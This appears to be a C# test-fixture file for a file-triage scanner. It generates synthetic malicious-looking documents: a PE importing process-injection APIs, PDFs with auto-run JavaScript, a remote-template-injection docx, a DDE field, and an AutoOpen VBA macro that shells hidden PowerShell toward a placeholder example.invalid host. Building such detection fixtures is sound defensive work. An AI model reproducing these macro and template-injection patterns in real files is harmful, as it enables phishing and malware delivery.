using System.IO.Compression;
using System.Text;

namespace Crypton.FileTriage.Tests;

/// <summary>
/// Tamamen sentetik test örnekleri. Gerçek zararlı yazılım içermez; hiçbir örnek çalıştırılabilir yük taşımaz.
/// Makro/DDE anahtar sözcükleri, kaynak dosyanın antivirüs imzalarına takılmaması için çalışma anında birleştirilir.
/// </summary>
public static class Samples
{
    private static string J(params string[] parts) => string.Concat(parts);

    /// <summary>Asgari PE32: RWX .text ve kernel32 enjeksiyon API'lerini içe aktaran .idata. Kod bölümü yalnızca sıfırdır.</summary>
    public static byte[] MiniPe(string[]? imports = null, int overlay = 0)
    {
        imports ??= new[] { "VirtualAllocEx", "WriteProcessMemory", "CreateRemoteThread" };
        var f = new byte[0x600 + overlay];
        var w = new BinaryWriter(new MemoryStream(f));
        w.Write((ushort)0x5A4D);
        w.Seek(0x3C, SeekOrigin.Begin); w.Write(0x80);
        w.Seek(0x80, SeekOrigin.Begin);
        w.Write(0x00004550u);
        // COFF
        w.Write((ushort)0x14C); w.Write((ushort)2); w.Write(0x5F5E1000u); w.Write(0u); w.Write(0u); w.Write((ushort)0xE0); w.Write((ushort)0x0102);
        // Optional header (PE32)
        w.Write((ushort)0x10B); w.Write((byte)14); w.Write((byte)0);
        w.Write(0x200u); w.Write(0x200u); w.Write(0u);
        w.Write(0x1000u); w.Write(0x1000u); w.Write(0x2000u);
        w.Write(0x400000u); w.Write(0x1000u); w.Write(0x200u);
        w.Write((ushort)6); w.Write((ushort)0); w.Write((ushort)0); w.Write((ushort)0); w.Write((ushort)6); w.Write((ushort)0);
        w.Write(0u); w.Write(0x3000u); w.Write(0x200u); w.Write(0u);
        w.Write((ushort)2); w.Write((ushort)0x8140);
        w.Write(0x100000u); w.Write(0x1000u); w.Write(0x100000u); w.Write(0x1000u);
        w.Write(0u); w.Write(16u);
        for (var i = 0; i < 16; i++)
        {
            if (i == 1) { w.Write(0x2000u); w.Write(40u); }
            else { w.Write(0u); w.Write(0u); }
        }
        void Sec(string name, uint vsize, uint va, uint rawSize, uint raw, uint ch)
        {
            var nb = new byte[8];
            Encoding.ASCII.GetBytes(name).CopyTo(nb, 0);
            w.Write(nb); w.Write(vsize); w.Write(va); w.Write(rawSize); w.Write(raw);
            w.Write(0u); w.Write(0u); w.Write((ushort)0); w.Write((ushort)0); w.Write(ch);
        }
        Sec(".text", 0x100, 0x1000, 0x200, 0x200, 0xE0000020);
        Sec(".idata", 0x200, 0x2000, 0x200, 0x400, 0xC0000040);
        // İçe aktarım tablosu (RVA 0x2000 → dosya 0x400)
        int Off(int rva) => rva - 0x2000 + 0x400;
        w.Seek(Off(0x2000), SeekOrigin.Begin);
        w.Write(0x2040u); w.Write(0u); w.Write(0u); w.Write(0x2100u); w.Write(0x2080u);
        w.Seek(Off(0x2100), SeekOrigin.Begin); w.Write(Encoding.ASCII.GetBytes("KERNEL32.dll\0"));
        for (var i = 0; i < imports.Length; i++)
        {
            var hn = 0x2120 + i * 0x20;
            w.Seek(Off(0x2040 + i * 4), SeekOrigin.Begin); w.Write((uint)hn);
            w.Seek(Off(0x2080 + i * 4), SeekOrigin.Begin); w.Write((uint)hn);
            w.Seek(Off(hn), SeekOrigin.Begin); w.Write((ushort)0); w.Write(Encoding.ASCII.GetBytes(imports[i] + "\0"));
        }
        for (var i = 0; i < overlay; i++) f[0x600 + i] = (byte)(i * 31 + 7);
        w.Flush();
        return f;
    }

    public static byte[] Pdf(string body) => Encoding.Latin1.GetBytes("%PDF-1.7\n" + body + "\ntrailer\n<< /Root 1 0 R >>\n%%EOF\n");

    public static byte[] PdfWithJs() => Pdf(
        "1 0 obj\n<< /Type /Catalog /OpenAction 2 0 R /Pages 3 0 R >>\nendobj\n" +
        "2 0 obj\n<< /Type /Action /S /JavaScript /JS (app.alert\\('sentetik test'\\);) >>\nendobj\n" +
        "3 0 obj\n<< /Type /Pages /Kids [] /Count 0 >>\nendobj\n" +
        "4 0 obj\n<< /Type /Annot /A << /S /URI /URI (http://example.invalid/landing) >> >>\nendobj");

    public static byte[] PdfWithHiddenJs()
    {
        var inner = Encoding.Latin1.GetBytes("<< /S /JavaScript /JS (this.print\\(\\)) >>");
        using var ms = new MemoryStream();
        using (var z = new ZLibStream(ms, CompressionLevel.Optimal, true)) z.Write(inner);
        var comp = ms.ToArray();
        var head = Encoding.Latin1.GetBytes($"%PDF-1.5\n1 0 obj\n<< /Type /ObjStm /Filter /FlateDecode /Length {comp.Length} >>\nstream\n");
        var tail = Encoding.Latin1.GetBytes("\nendstream\nendobj\n%%EOF\n");
        return head.Concat(comp).Concat(tail).ToArray();
    }

    /// <summary>MS-OVBA: yalnızca düz (literal) belirteçlerle geçerli sıkıştırılmış kapsayıcı.</summary>
    public static byte[] VbaCompress(byte[] data)
    {
        var o = new List<byte> { 1 };
        for (var start = 0; start < data.Length; start += 3000)
        {
            var n = Math.Min(3000, data.Length - start);
            var chunk = new List<byte>();
            for (var i = 0; i < n; i += 8)
            {
                chunk.Add(0);
                for (var k = i; k < Math.Min(i + 8, n); k++) chunk.Add(data[start + k]);
            }
            var header = (ushort)(0x8000 | 0x3000 | (chunk.Count + 2 - 3));
            o.Add((byte)header); o.Add((byte)(header >> 8));
            o.AddRange(chunk);
        }
        return o.ToArray();
    }

    public static byte[] VbaDir(params string[] modules)
    {
        var ms = new MemoryStream();
        var w = new BinaryWriter(ms);
        void Rec(ushort id, byte[] body) { w.Write(id); w.Write((uint)body.Length); w.Write(body); }
        Rec(0x0001, BitConverter.GetBytes(1u)); // PROJECTSYSKIND
        // PROJECTVERSION: boyut alanı 4, veri 6 bayt
        w.Write((ushort)0x0009); w.Write(4u); w.Write(1u); w.Write((ushort)1);
        foreach (var m in modules)
        {
            Rec(0x0019, Encoding.Latin1.GetBytes(m));
            Rec(0x001A, Encoding.Latin1.GetBytes(m));
            Rec(0x0032, Encoding.Unicode.GetBytes(m));
            Rec(0x0031, BitConverter.GetBytes(0u));
            Rec(0x002B, Array.Empty<byte>());
        }
        Rec(0x0010, Array.Empty<byte>());
        return VbaCompress(ms.ToArray());
    }

    public sealed class Node(string name, byte[]? data = null, params Node[] children)
    {
        public string Name { get; } = name;
        public byte[]? Data { get; } = data;
        public Node[] Children { get; } = children;
        public bool IsStorage => Data == null;
    }

    /// <summary>Asgari CFB (v3, 512 bayt sektör) yazıcısı. Mini akış kullanılmaz (kesme değeri 0).</summary>
    public static byte[] Cfb(params Node[] rootChildren)
    {
        const uint End = 0xFFFFFFFE, Free = 0xFFFFFFFF, FatSect = 0xFFFFFFFD, None = 0xFFFFFFFF;
        var root = new Node("Root Entry", null, rootChildren);
        var flat = new List<Node>();
        void Flatten(Node n) { flat.Add(n); foreach (var c in n.Children) Flatten(c); }
        Flatten(root);
        var id = flat.Select((n, i) => (n, i)).ToDictionary(x => x.n, x => x.i);
        var dirSectors = (flat.Count * 128 + 511) / 512;
        var streamSectors = flat.Where(n => n.Data is { Length: > 0 }).Sum(n => (n.Data!.Length + 511) / 512);
        var fatSectors = 1;
        while (fatSectors * 128 < fatSectors + dirSectors + streamSectors) fatSectors++;
        var total = fatSectors + dirSectors + streamSectors;
        var fat = Enumerable.Repeat(Free, fatSectors * 128).ToArray();
        for (var i = 0; i < fatSectors; i++) fat[i] = FatSect;
        var next = fatSectors;
        uint Chain(int count)
        {
            var start = next;
            for (var i = 0; i < count; i++) fat[next + i] = i == count - 1 ? End : (uint)(next + i + 1);
            next += count;
            return (uint)start;
        }
        var firstDir = Chain(dirSectors);
        var starts = new Dictionary<Node, uint>();
        foreach (var n in flat.Where(n => n.Data is { Length: > 0 })) starts[n] = Chain((n.Data!.Length + 511) / 512);

        var file = new byte[512 * (1 + total)];
        var w = new BinaryWriter(new MemoryStream(file));
        w.Write(new byte[] { 0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1 });
        w.Write(new byte[16]);
        w.Write((ushort)0x3E); w.Write((ushort)3); w.Write((ushort)0xFFFE); w.Write((ushort)9); w.Write((ushort)6);
        w.Write(new byte[6]); w.Write(0u); w.Write((uint)fatSectors); w.Write(firstDir); w.Write(0u);
        w.Write(0u); // mini akış kesme değeri
        w.Write(End); w.Write(0u); w.Write(End); w.Write(0u);
        for (var i = 0; i < 109; i++) w.Write(i < fatSectors ? (uint)i : Free);
        for (var i = 0; i < fat.Length; i++) { w.Seek(512 + i * 4, SeekOrigin.Begin); w.Write(fat[i]); }

        for (var i = 0; i < flat.Count; i++)
        {
            var n = flat[i];
            var parent = flat.FirstOrDefault(p => p.Children.Contains(n));
            uint right = None;
            if (parent != null)
            {
                var idx = Array.IndexOf(parent.Children, n);
                if (idx + 1 < parent.Children.Length) right = (uint)id[parent.Children[idx + 1]];
            }
            var off = 512 * (1 + (int)firstDir) + i * 128;
            w.Seek(off, SeekOrigin.Begin);
            var nb = Encoding.Unicode.GetBytes(n.Name + "\0");
            w.Write(nb);
            w.Seek(off + 64, SeekOrigin.Begin);
            w.Write((ushort)nb.Length);
            w.Write((byte)(i == 0 ? 5 : n.IsStorage ? 1 : 2));
            w.Write((byte)1);
            w.Write(None); w.Write(right); w.Write(n.Children.Length > 0 ? (uint)id[n.Children[0]] : None);
            w.Seek(off + 116, SeekOrigin.Begin);
            w.Write(starts.TryGetValue(n, out var s) ? s : End);
            w.Write((uint)(n.Data?.Length ?? 0)); w.Write(0u);
        }
        foreach (var (n, s) in starts) Array.Copy(n.Data!, 0, file, 512 * (1 + (int)s), n.Data!.Length);
        w.Flush();
        return file;
    }

    public static string MacroSource => J(
        "Attribute VB_Name = \"Module1\"\r\nSub Auto", "Open()\r\n  Dim s\r\n  s = \"power", "shell -nop -w hid", "den\"\r\n",
        "  ' sentetik test\r\n  Sh", "ell s & \" http://example.invalid/x\", 0\r\nEnd Sub\r\n");

    public static byte[] VbaProject(string? source = null) => Cfb(
        new Node("VBA", null,
            new Node("dir", VbaDir("Module1")),
            new Node("Module1", VbaCompress(Encoding.Latin1.GetBytes(source ?? MacroSource))),
            new Node("_VBA_PROJECT", new byte[] { 0xCC, 0x61, 0xFF, 0xFF, 0, 0, 0 })),
        new Node("PROJECT", Encoding.ASCII.GetBytes("ID=\"{00000000-0000-0000-0000-000000000000}\"\r\nModule=Module1\r\n")));

    public static byte[] Zip(params (string name, byte[] data)[] entries)
    {
        using var ms = new MemoryStream();
        using (var z = new ZipArchive(ms, ZipArchiveMode.Create, true))
            foreach (var (name, data) in entries)
            {
                using var s = z.CreateEntry(name).Open();
                s.Write(data);
            }
        return ms.ToArray();
    }

    private static byte[] U(string s) => Encoding.UTF8.GetBytes(s);

    public static byte[] Docm(byte[] vbaProject) => Zip(
        ("[Content_Types].xml", U("<?xml version=\"1.0\"?><Types xmlns=\"http://schemas.openxmlformats.org/package/2006/content-types\"><Override PartName=\"/word/document.xml\" ContentType=\"application/vnd.ms-word.document.macroEnabled.main+xml\"/><Default Extension=\"bin\" ContentType=\"application/vnd.ms-office.vbaProject\"/></Types>")),
        ("_rels/.rels", U("<?xml version=\"1.0\"?><Relationships xmlns=\"http://schemas.openxmlformats.org/package/2006/relationships\"><Relationship Id=\"rId1\" Type=\"http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument\" Target=\"word/document.xml\"/></Relationships>")),
        ("word/document.xml", U("<w:document xmlns:w=\"http://schemas.openxmlformats.org/wordprocessingml/2006/main\"><w:body><w:p><w:r><w:t>Sentetik test belgesi</w:t></w:r></w:p></w:body></w:document>")),
        ("word/vbaProject.bin", vbaProject));

    public static byte[] DocxTemplateInjection() => Zip(
        ("[Content_Types].xml", U("<?xml version=\"1.0\"?><Types xmlns=\"http://schemas.openxmlformats.org/package/2006/content-types\"/>")),
        ("_rels/.rels", U("<Relationships xmlns=\"http://schemas.openxmlformats.org/package/2006/relationships\"><Relationship Id=\"rId1\" Type=\"http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument\" Target=\"word/document.xml\"/></Relationships>")),
        ("word/document.xml", U("<w:document xmlns:w=\"x\"><w:body><w:p><w:r><w:t>Fatura</w:t></w:r></w:p></w:body></w:document>")),
        ("word/settings.xml", U("<w:settings xmlns:w=\"x\"><w:attachedTemplate r:id=\"rId1\"/></w:settings>")),
        ("word/_rels/settings.xml.rels", U("<Relationships xmlns=\"http://schemas.openxmlformats.org/package/2006/relationships\"><Relationship Id=\"rId1\" Type=\"http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate\" Target=\"http://template.example.invalid/t.dotm\" TargetMode=\"External\"/></Relationships>")));

    /// <summary>İki instrText'e bölünmüş zararsız alan kodu (hedef: notepad).</summary>
    public static byte[] DocxDde() => Zip(
        ("[Content_Types].xml", U("<Types/>")),
        ("word/document.xml", U(J("<w:document xmlns:w=\"x\"><w:body><w:p><w:r><w:instrText> D", "DE</w:instrText></w:r><w:r><w:instrText>AU", "TO notepad</w:instrText></w:r></w:p></w:body></w:document>"))));

    /// <summary>LNK: göreli yol + argüman + simge (Unicode).</summary>
    public static byte[] Lnk(string relPath, string args, string icon)
    {
        var ms = new MemoryStream();
        var w = new BinaryWriter(ms);
        w.Write(0x4Cu);
        w.Write(new byte[] { 0x01, 0x14, 0x02, 0, 0, 0, 0, 0, 0xC0, 0, 0, 0, 0, 0, 0, 0x46 });
        w.Write(0x08u | 0x20u | 0x40u | 0x80u); // HasRelativePath | HasArguments | HasIconLocation | IsUnicode
        w.Write(0u); w.Write(new byte[24]); w.Write(0u); w.Write(0u); w.Write(7u); w.Write((ushort)0); w.Write(new byte[10]);
        foreach (var s in new[] { relPath, args, icon }) { w.Write((ushort)s.Length); w.Write(Encoding.Unicode.GetBytes(s)); }
        w.Write(0u);
        return ms.ToArray();
    }

    public static byte[] Iso(params string[] files)
    {
        var d = new byte[2048 * 24];
        var pvd = 0x8000;
        d[pvd] = 1; Encoding.ASCII.GetBytes("CD001").CopyTo(d, pvd + 1); d[pvd + 6] = 1;
        Encoding.ASCII.GetBytes("SENTETIK".PadRight(32)).CopyTo(d, pvd + 40);
        void Rec(int off, uint lba, uint size, byte flags, byte[] name)
        {
            var len = (byte)(33 + name.Length + (name.Length % 2 == 0 ? 1 : 0));
            d[off] = len;
            BitConverter.GetBytes(lba).CopyTo(d, off + 2);
            BitConverter.GetBytes(size).CopyTo(d, off + 10);
            d[off + 25] = flags;
            d[off + 32] = (byte)name.Length;
            name.CopyTo(d, off + 33);
        }
        Rec(pvd + 156, 20, 2048, 2, new byte[] { 0 });
        var p = 20 * 2048;
        Rec(p, 20, 2048, 2, new byte[] { 0 }); p += d[p];
        Rec(p, 20, 2048, 2, new byte[] { 1 }); p += d[p];
        foreach (var f in files) { Rec(p, 22, 100, 0, Encoding.ASCII.GetBytes(f + ";1")); p += d[p]; }
        return d;
    }

    /// <summary>BIFF8 Workbook akışı: tek bir Excel 4.0 makro sayfası (BOUNDSHEET dt=1, gizli).</summary>
    public static byte[] XlsWithXlm()
    {
        var ms = new MemoryStream();
        var w = new BinaryWriter(ms);
        w.Write((ushort)0x0809); w.Write((ushort)16); w.Write(new byte[16]); // BOF
        var name = Encoding.Latin1.GetBytes("Makro1");
        w.Write((ushort)0x0085); w.Write((ushort)(8 + name.Length));
        w.Write(0u); w.Write((byte)1); w.Write((byte)1); w.Write((byte)name.Length); w.Write((byte)0); w.Write(name);
        w.Write((ushort)0x000A); w.Write((ushort)0); // EOF
        return Cfb(new Node("Workbook", ms.ToArray()));
    }
}
